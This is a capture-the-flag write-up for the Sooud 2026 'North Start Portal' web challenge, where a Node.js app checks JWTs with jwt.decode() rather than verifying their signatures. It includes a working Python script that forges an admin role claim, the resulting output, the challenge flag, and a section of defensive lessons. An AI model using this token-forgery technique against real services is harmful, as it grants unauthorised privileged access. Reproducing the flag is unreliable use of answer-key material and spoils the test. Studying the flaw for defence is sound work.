# North Start Portal

## Challenge Information

| Field | Value |
| --- | --- |
| Event | Sooud 2026 (رویداد صعود 1405) |
| Year | 2026 |
| Category | Web / Vulnerability Identification and Management |
| Difficulty | Not Specified |
| Points | 250 |
| CTFd ID | 80 |
| URL | https://north-portal.rnicomp.ir |

> **Provenance note.** This challenge is from the Sooud 2026 (رویداد صعود 1405) event. The preserved solve record and the original source package are published in this challenge directory; see the [event README](../README.md).

## Challenge Description

Northstar Portal is a small account application. Users can register with a username and password, sign in, and view a homepage. The homepage displays a flag to administrator accounts. The application's source code and a running instance were provided. The objective was to obtain the flag.

## Technical Background

The source package is a small Node.js/Express app (`server.js`) that uses `bcryptjs` for password hashing and `jsonwebtoken` for JWT handling.

The critical bug is in `/api/home`: it uses `jwt.decode()` instead of `jwt.verify()`. `decode()` only parses the JWT payload and does not verify the signature. Because the server trusts the decoded `role` claim, a user can register a normal account, obtain a validly signed user token, change the payload role to `nadmin`, and keep the original signature. The server accepts the tampered token and returns the flag.

## Analysis Overview

### 1. Extract and inspect the source

```bash
mkdir -p northsrc && cd northsrc
unzip -o /home/solcoteh/Downloads/dist.zip
find . -maxdepth 3 -type f
```

Files:

```text
./Dockerfile
./docker-compose.yml
./.env.example
./.gitignore
./package.json
./public/home.html
./public/home.js
./public/login.html
./public/login.js
./public/register.html
./public/register.js
./public/style.css
./server.js
```

### 2. Identify the vulnerable code path

Relevant `server.js` code:

```js
app.post('/api/register', async (req, res) => {
  // username: /^[a-zA-Z0-9_.-]{3,32}$/
  // password: 8..72 chars
  const passwordHash = await bcrypt.hash(password, 10);
  const user = { id: nextUserId++, username, passwordHash, role: 'user' };
  users.set(username.toLowerCase(), user);
  ...
});

app.post('/api/login', async (req, res) => {
  ...
  const token = jwt.sign(
    { sub: String(user.id), username: user.username, role: user.role },
    JWT_SECRET,
    { algorithm: 'HS256', expiresIn: '1h' }
  );
  return res.json({ token, tokenType: 'Bearer', expiresIn: 3600 });
});

app.get('/api/home', (req, res) => {
  const authorization = req.get('authorization') || '';
  const match = authorization.match(/^Bearer\s+(.+)$/i);
  if (!match) return res.status(401).json({ error: 'A Bearer token is required.' });

  const claims = jwt.decode(match[1]);   // BUG: signature is not verified
  if (!claims || typeof claims !== 'object' || !claims.username || !claims.role) {
    return res.status(401).json({ error: 'Invalid token.' });
  }

  const response = {
    message: `Welcome, ${claims.username}!`,
    username: claims.username,
    role: claims.role
  };

  if (claims.role === 'nadmin') {        // admin role name is nadmin
    response.flag = FLAG;
  }

  return res.json(response);
});
```

Two key facts:

1. `/api/home` uses `jwt.decode`, not `jwt.verify`.
2. The privileged role is `nadmin`.

### 3. Register, log in, and forge the role claim

The following Python script registers a user, logs in, tampers with the JWT payload, and requests `/api/home`:

```python
import json, base64, urllib.request

base = 'https://north-portal.rnicomp.ir'

def req(path, data=None, headers=None):
    h = {'Content-Type': 'application/json', 'User-Agent': 'Mozilla/5.0'}
    if headers:
        h.update(headers)
    r = urllib.request.Request(
        base + path,
        data=json.dumps(data).encode() if data is not None else None,
        headers=h,
        method='POST' if data is not None else 'GET'
    )
    try:
        with urllib.request.urlopen(r, timeout=15) as resp:
            return resp.status, resp.read().decode()
    except Exception as e:
        return getattr(e, 'code', 0), getattr(e, 'read', lambda: b'')().decode() if hasattr(e, 'read') else str(e)

# 1) Register
print(req('/api/register', {
    'username': 'soltest_01',
    'password': 'Passw0rd!123'
}))

# 2) Login and get JWT
st, body = req('/api/login', {
    'username': 'soltest_01',
    'password': 'Passw0rd!123'
})
print(st, body)
tok = json.loads(body)['token']

# 3) Decode payload
h, p, s = tok.split('.')
pad = '=' * (-len(p) % 4)
payload = json.loads(base64.urlsafe_b64decode(p + pad))
print('payload:', payload)

# 4) Change role to nadmin without touching the signature
payload['role'] = 'nadmin'
p2 = base64.urlsafe_b64encode(
    json.dumps(payload, separators=(',', ':')).encode()
).rstrip(b'=').decode()

forged = h + '.' + p2 + '.' + s

# 5) Request home with forged token
st, body = req('/api/home', headers={'Authorization': 'Bearer ' + forged})
print(st, body)
```

Observed output:

```text
(201, '{"message":"Registration successful. You can now log in."}')
200 {"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9....","tokenType":"Bearer","expiresIn":3600}
payload: {'sub': '6', 'username': 'soltest_01', 'role': 'user', 'iat': 1798095793, 'exp': 1798099393}
200 {"message":"Welcome, soltest_01!","username":"soltest_01","role":"nadmin","flag":"sooud{northportal_53c7879acc102376}"}
```

### 4. Submit the flag

The flag was submitted through the CTFd challenge attempt API (`challenge_id: 80`) and accepted as `correct`.

## Key Findings

- The app used `jwt.decode()` on `/api/home`, which does not verify JWT signatures.
- The privileged role name was `nadmin`.
- A normal user token could be tampered to `role=nadmin` and still be accepted.
- Flag: `sooud{northportal_53c7879acc102376}`

## Lessons Learned

- `decode` and `verify` are not interchangeable; token parsing is not authentication.
- Authorization decisions must be based on verified server-side claims or server session state.
- Source review quickly reveals trust-boundary mistakes like unsigned claim acceptance.

## Defensive Insights

- Use `jwt.verify(token, secret, { algorithms: ['HS256'] })` and reject invalid signatures/expiry.
- Do not trust sensitive claims such as roles from unverified tokens.
- Consider storing roles server-side and using minimal token claims.

## Related Files and Assets

| Path | Description |
| --- | --- |
| [source/original/dist.zip](source/original/dist.zip) | Original delivered source package (preserved byte-for-byte). |
| [source/extracted/](source/extracted/) | Complete outer extraction of the source package. |
| [../source-manifest.tsv](../source-manifest.tsv) | Event-level source inventory with sizes and SHA-256 digests. |

## References

- `jsonwebtoken` documentation (`decode` vs `verify`) — https://github.com/auth0/node-jsonwebtoken
- OWASP: Broken Access Control — https://owasp.org/Top10/A01_2021-Broken_Access_Control/

## Original Source

- **Original package:** `dist.zip` (delivered with the challenge).
- **Original language:** English source code and Persian challenge prompt.
- **Materials used:** `server.js`, `package.json`, Docker files, public assets, and the live `/api/register`, `/api/login`, `/api/home` endpoints.
- **Editorial note:** This writeup is an English reconstruction from the preserved solve record. The original source package is published unchanged under `source/`.

---

[Event README](../README.md) · [Repository README](../../README.md)
